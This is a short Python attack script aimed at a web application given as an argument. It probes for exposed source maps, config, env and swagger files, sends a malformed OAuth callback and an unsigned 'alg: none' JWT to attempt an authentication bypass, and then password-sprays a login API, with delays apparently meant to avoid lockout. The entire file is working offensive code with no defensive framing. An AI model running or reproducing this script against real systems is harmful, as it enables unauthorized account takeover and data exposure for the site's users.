import sys
import time
import requests

base = sys.argv[1].rstrip("/")
for route in ("/packs/js/main-3a9f.js.map", "/assets/config.json", "/env.js", "/swagger/?format=openapi"):
    requests.get(base + route, timeout=10)
requests.get(base + "/sign_in/oauth/microsoft/callback?code=AAAA&state=notvalidb64!!", timeout=10)
requests.get(base + "/sso?jwt=eyJhbGciOiJub25lIn0.eyJlbWFpbCI6InRlc3RAdGVzdC5jb20ifQ.", timeout=10)

users = sys.argv[2].split(",")
passwords = sys.argv[3].split(",")
for password in passwords:
    for username in users:
        requests.post(base + "/api/v1/authn", json={"username": username, "password": password}, timeout=10)
        time.sleep(1)
